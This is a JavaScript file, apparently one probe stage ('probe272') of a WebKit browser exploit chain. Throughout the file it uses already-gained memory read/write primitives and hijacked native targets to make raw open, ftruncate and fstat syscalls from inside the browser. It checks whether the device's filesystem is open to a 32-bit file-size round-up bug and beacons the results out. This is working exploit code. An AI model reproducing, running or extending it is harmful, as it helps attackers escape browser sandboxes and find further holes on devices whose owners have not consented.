// probe272 — PFS audit P0: filesystem oracle.
// Create a file, ftruncate to 4 GiB, fstat the size.
//   ftruncate=0 and st_size=0x100000000 -> dpfs2-backed (32-bit round-up live)
//   EFBIG/ENOSPC/EINVAL                  -> pfs/ppr_pfs (safe path)
const P272_PATH = '/user/system/webkit/webbrowser/p272_' + ((typeof KEY_NONCE === 'number' ? KEY_NONCE : 0) >>> 0).toString(16);

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P272_path = 0, P272_stbuf = 0;
let P272_fd = -1, P272_trunc = -2, P272_fstat = -2;

function P272_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P272_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function poc_prepare() {
  P272_path = P272_str(P272_PATH);
  P272_stbuf = malloc(0x80);
  for (let i = 0; i < 0x80; i++) write8(P272_stbuf + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P272_path, 0x202, 0x1c0], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  const fdN = P272_prev(1);
  P272_fd = fdN === null ? -1 : Number(fdN);
  return [
    { rax: 480, address: t.syscall_wrapper, args: [P272_fd, 0x100000000], tag: 'trunc4g' },
    { rax: 189, address: t.syscall_wrapper, args: [P272_fd, P272_stbuf], tag: 'fstat' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (idx) => stage_view.getUint32(0xc000 + idx * 8, true) | 0;
  const ghi = (idx) => stage_view.getUint32(0xc000 + idx * 8 + 4, true) | 0;
  P272_trunc = g(1); P272_fstat = g(2);
  const q = (off) => {
    const lo = stage_view.getUint32(P272_stbuf - base + off, true);
    const hi = stage_view.getUint32(P272_stbuf - base + off + 4, true);
    return (BigInt(hi) << 32n) | BigInt(lo);
  };
  const ino = q(0x08), size48 = q(0x48), size58 = q(0x58);
  beacon('P272', `fd=${P272_fd}|trunc=${P272_trunc}|fstat=${P272_fstat}|ino=0x${ino.toString(16)}|size@48=0x${size48.toString(16)}|size@58=0x${size58.toString(16)}`);
}
